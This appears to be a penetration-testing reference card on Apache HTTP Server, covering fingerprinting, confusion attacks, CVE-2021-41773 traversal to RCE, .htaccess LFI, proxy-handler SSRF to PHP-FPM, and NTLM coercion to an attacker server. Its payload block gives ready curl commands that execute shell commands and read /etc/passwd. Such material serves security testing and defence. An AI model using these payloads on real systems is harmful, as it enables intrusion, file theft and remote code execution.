# Apache HTTP Server Pentesting

`network-services-pentesting/pentesting-web/apache.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/apache.md)

> Apache fingerprinting plus handler/filename/documentroot confusion, mod_rewrite proxy splitting, .htaccess LFI, malicious DSO modules and version-specific CVEs that turn config semantics into source disclosure, SSRF, LFI and RCE.

## Fire when you see (fingerprints)
- Server: Apache/2.4.x banner
- AddHandler/AddType application/x-httpd-php mappings in config
- /server-status, /server-status?auto, /server-info, /balancer-manager endpoints reachable
- mod_rewrite RewriteRule with [P] flag or ProxyPassMatch reflecting $1/$2 into backend URL
- UserDir directive (/~user/ URLs)
- RewriteRule substitutions ending in .php or forcing [H=application/x-httpd-php]
- Debian/Ubuntu default <Directory /usr/share> Require all granted
- AllowEncodedSlashes On (esp. with MergeSlashes Off on Windows)
- cgi-bin/ scripts; type-map (.var) handler enabled
- UnsafeAllow3F / UnsafePrefixStat flags present in mod_rewrite config
- 404 for /vpn/media/*.ico with large body (NetScaler disguised PHP handler)


## Detection
- Enumerate built-in handlers: curl /server-status?auto, /server-info?config, /server-info?list, /balancer-manager
- grep server-info?config output for ProxyPass|ProxyPassMatch|SetHandler|AddHandler|AddType|ScriptAlias|ExecCGI|DAV On|AllowOverride
- Fingerprint exact version (2.4.64 RewriteCond expr always-true; 2.4.60/.61 AddType source disclosure regression; 2.4.0-2.4.68 UserDir /./ disclosure)
- White-box: grep configs for RewriteRule.*[P], ProxyPassMatch, UnsafeAllow3F, UnsafePrefixStat, RewriteCond expr, AddType x-httpd, (RequestHeader|Header).*Content-Type
- Dump runtime modules: apachectl -M / httpd -M; correlate each LoadModule with binary hash, package ownership, mtime vs ctime
- Compare same URL with browser vs Googlebot UA / different referers to detect conditional cloaking (status, headers, body length, hash)
- NetScaler: grep configs for application/x-httpd-php|php_flag|AliasMatch|RewriteRule and web dirs for <?php|eval(|base64_decode(|shell_exec(; check /bin/sh SUID, /tmp/.uxdport, loopback listeners


## Exploitation
- Filename Confusion / path truncation: append %3F (encoded ?) to truncate r->filename and read sibling files — curl /user/orange%2Fsecret.yml%3F
- Mislead RewriteFlag: upload image containing PHP, request /upload/1.gif%3fooo.php so rule treats .php-suffixed URL as PHP and executes embedded code
- ACL bypass: /admin.php%3Fooo.php reaches PHP-FPM which strips after ? and serves protected admin.php
- DocumentRoot confusion: RewriteRule rewriting to /$1.html lets request resolve against filesystem root, enabling file access and source disclosure
- Server-side source disclosure: append %3F to leak CGI/PHP source (curl /cgi-bin/download.cgi%3F; cross-vhost /var/www.local/config.php%3F with Host: static.local)
- Local Gadgets under /usr/share (Debian/Ubuntu): abuse websocketd dump-env.php, jpgraph/jquery-jfeed/moodle file-read gadgets, magpie_debug.php SSRF, PHPUnit/phpLiteAdmin RCE; symlink jailbreak via cacti/solr/mediawiki/simplesamlphp
- Handler Confusion: AddType==AddHandler legacy equivalence — attacker-controlled Content-Type invoked as handler via CGI local redirect (Location: /... + Content-Type:)
- Invoke arbitrary handlers via CRLF in CGI response or SSRF with full header control: Content-Type:server-status → reach local-only status; Content-Type:proxy:http://... → full SSRF; proxy:unix:/run/php/php-fpm.sock|fcgi://... → PHP-FPM exec; pearcmd.php → RCE
- CVE-2021-41773 path traversal to cgi-bin → RCE (curl .%2e/.%2e/bin/sh --data 'echo;id')
- LFI via .htaccess ErrorDocument 404 %{file:/etc/passwd} (ap_expr) when AllowOverride FileInfo; rename root-owned .htaccess if parent dir is tenant-writable
- Reverse-proxy request splitting: fuzz RewriteRule [P]/ProxyPassMatch captures with %0d%0a, encoded ?#;, duplicate slashes/dot segments
- Windows UNC/NTLM coercion: curl /%5C%5Cattacker-server/path → outbound SMB auth, chain to NTLM relay; malicious .var type-map file same class
- NetScaler: writable config + AddHandler/AliasMatch disguise PHP behind .deb/.sig/.ico asset names; shells return 404 with output in body or read base64 from HTTP_NSC_* headers; HTTP_X_UX_* header-chunked TCP bridge to loopback proxy


## Escalation
- Source disclosure → harvest DB creds/API keys from config.php/vhost configs → authenticated access
- SSRF via proxy: handler → internal services / PHP-FPM socket → RCE via pearcmd.php
- File-read/handler-confusion primitive → chain to outdated local PHPUnit/phpLiteAdmin gadget → RCE
- Malicious DSO module (post-root) → trusted-origin proxying, response/HTML injection, server-side CSP header removal
- Windows UNC coercion → captured NTLM → relay → lateral movement
- NetScaler web endpoint → loopback proxy bridge → pivot to appliance-internal hosts


## Bypasses
- %3F (encoded ?) truncation bypasses path and ACL restrictions, re-enabled by UnsafeAllow3F
- PHP-FPM stripping everything after ? bypasses <Files> auth on .php
- 2.4.64 RewriteCond expr evaluates all tests to true — bypasses IP/header/path gates and negative conditions
- AllowEncodedSlashes On + MergeSlashes Off bypasses path normalization on Windows 2.4.65-
- server-info does not list .htaccess directives — absence there does not prove a directory is clean
- 404 status with large body hides webshell output from status-code-only review


## Payloads
```
curl http://server/user/orange%2Fsecret.yml%3F
curl http://server/upload/1.gif%3fooo.php
curl http://server/admin.php%3Fooo.php
curl http://172.18.0.15/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh --data 'echo Content-Type: text/plain; echo; id'
ErrorDocument 404 %{file:/etc/passwd}
Content-Type:proxy:unix:/run/php/php-fpm.sock|fcgi://127.0.0.1/usr/local/lib/php/pearcmd.php
curl http://server/%5C%5Cattacker-server/path/to
AliasMatch ^/vpn/media/(.+).ico$ /var/netscaler/gui/vpn/scripts/linux/$1.sig + AddHandler application/x-httpd-php .sig
```


## Tools
- curl (--path-as-is to preserve dot segments)
- apachectl -M / apache2ctl -M / httpd -M
- readelf, strings, sha256sum, dpkg-query/rpm -qf for module audit
- Horizon3-style config greps
- ZeroNights ModSecurity/APR double-response technique (source disclosure)


## Notes
- Orange Tsai 'Confusion Attacks' (blog.orange.tw 2024) is the source for Filename/DocumentRoot/Handler confusion classes
- Many version-specific primitives map to the official Apache 2.4 vulnerabilities list; confirm exact version before testing
- X-Forwarded-For auto-added on proxy handler prevents cloud-metadata SSRF
- SUID /bin/sh in the NetScaler chain is supporting context, not a portable privesc recipe


## Related
- pentesting-web/http-request-smuggling
- pentesting-web/command-injection
- network-services-pentesting/pentesting-web/cgi.md
- network-services-pentesting/pentesting-web/citrix-netscaler.md
- put-method-webdav.md
- Docker PHP LFI / pearcmd technique

